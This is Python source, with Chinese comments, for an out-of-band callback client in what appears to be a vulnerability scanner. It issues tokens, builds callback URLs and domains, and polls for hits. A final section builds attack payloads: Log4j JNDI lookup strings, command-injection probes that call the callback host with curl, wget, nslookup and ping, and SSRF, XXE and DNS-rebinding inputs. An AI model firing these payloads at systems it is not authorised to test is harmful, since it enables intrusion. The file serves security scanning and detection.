"""OOB 反连客户端 —— 扫描器端使用，提供简洁 API"""

import hashlib
import random
import string
import time
from typing import Optional, Dict, Any, List

from modules.oob.token_store import TokenStore, TokenEntry


class OOBClient:
    """
    OOB 反连客户端

    使用流程：
        1. token = client.generate_token()          # 生成唯一 token
        2. url = client.get_http_url(token)          # 获取 HTTP 回调地址
        3. domain = client.get_dns_domain(token)     # 获取 DNS 回调域名
        4. 构造 payload 发送（由 POC 执行）
        5. result = await client.poll(token, 30)     # 轮询等待回调
        6. if result and result.hit_count > 0:       # 确认漏洞
               ...
    """

    def __init__(self, store: TokenStore,
                 http_base_url: str = "http://127.0.0.1:8080",
                 dns_domain_suffix: str = "oob.local"):
        self.store = store
        self.http_base_url = http_base_url.rstrip("/")
        self.dns_domain_suffix = dns_domain_suffix

    def generate_token(self, prefix: str = "ws", length: int = 16) -> str:
        """
        生成唯一 token。

        格式: <prefix>_<random>_<timestamp_hash>
        例如: ws_a3k9m2p7_8f2a1c
        """
        rand = "".join(random.choices(string.ascii_lowercase + string.digits, k=length))
        ts_hash = hashlib.md5(str(time.time()).encode()).hexdigest()[:6]
        return f"{prefix}_{rand}_{ts_hash}"

    def get_http_url(self, token: str) -> str:
        """获取该 token 的 HTTP 回调完整 URL"""
        return f"{self.http_base_url}/c/{token}"

    def get_dns_domain(self, token: str) -> str:
        """获取该 token 的 DNS 回调域名"""
        return f"{token}.{self.dns_domain_suffix}"

    async def register(self, token: str, ttl: Optional[int] = None,
                       metadata: Optional[Dict[str, Any]] = None) -> TokenEntry:
        """在存储中注册 token（扫描前调用）"""
        return await self.store.register(token, ttl=ttl, metadata=metadata)

    async def poll(self, token: str, timeout: float = 30.0,
                   interval: float = 1.0) -> Optional[TokenEntry]:
        """
        轮询等待回调。

        在 timeout 秒内每隔 interval 秒检查一次。
        如果收到回调，返回 TokenEntry；超时返回 None。
        """
        return await self.store.poll(token, timeout=timeout, interval=interval)

    async def quick_check(self, token: str, timeout: float = 30.0) -> bool:
        """
        快速检查 token 是否收到回调，返回布尔值。
        """
        entry = await self.poll(token, timeout=timeout)
        return entry is not None and entry.hit_count > 0

    async def get_records(self, token: str) -> List[Dict[str, Any]]:
        """获取 token 的所有回调记录"""
        entry = await self.store.get(token)
        if not entry:
            return []
        return [
            {
                "protocol": r.protocol,
                "source_ip": r.source_ip,
                "timestamp": r.timestamp,
                "data": r.data,
            }
            for r in entry.records
        ]

    # ========== 常用 payload 构造器 ==========

    def payload_log4j_jndi(self, token: str) -> str:
        """Log4j JNDI 注入 payload"""
        domain = self.get_dns_domain(token)
        return f"${{jndi:ldap://{domain}/a}}"

    def payload_log4j_jndi2(self, token: str) -> str:
        """Log4j JNDI 注入 payload（绕过版本）"""
        domain = self.get_dns_domain(token)
        return f"${{jndi:dns://{domain}/a}}"

    def payload_ssrf_url(self, token: str) -> str:
        """SSRF 反连 payload（URL形式）"""
        return self.get_http_url(token)

    def payload_cmdi_curl(self, token: str) -> str:
        """命令注入 OOB payload（curl）"""
        url = self.get_http_url(token)
        return f"curl {url}"

    def payload_cmdi_wget(self, token: str) -> str:
        """命令注入 OOB payload（wget）"""
        url = self.get_http_url(token)
        return f"wget -qO- {url}"

    def payload_cmdi_nslookup(self, token: str) -> str:
        """命令注入 OOB payload（nslookup）"""
        domain = self.get_dns_domain(token)
        return f"nslookup {domain}"

    def payload_cmdi_ping(self, token: str) -> str:
        """命令注入 OOB payload（ping）"""
        domain = self.get_dns_domain(token)
        return f"ping -c 1 {domain}"

    def payload_xxe_oob(self, token: str) -> str:
        """XXE OOB payload（DTD）"""
        domain = self.get_dns_domain(token)
        return f"http://{domain}/xxe.dtd"

    def payload_dns_rebind(self, token: str) -> str:
        """DNS Rebinding payload"""
        return self.get_dns_domain(token)
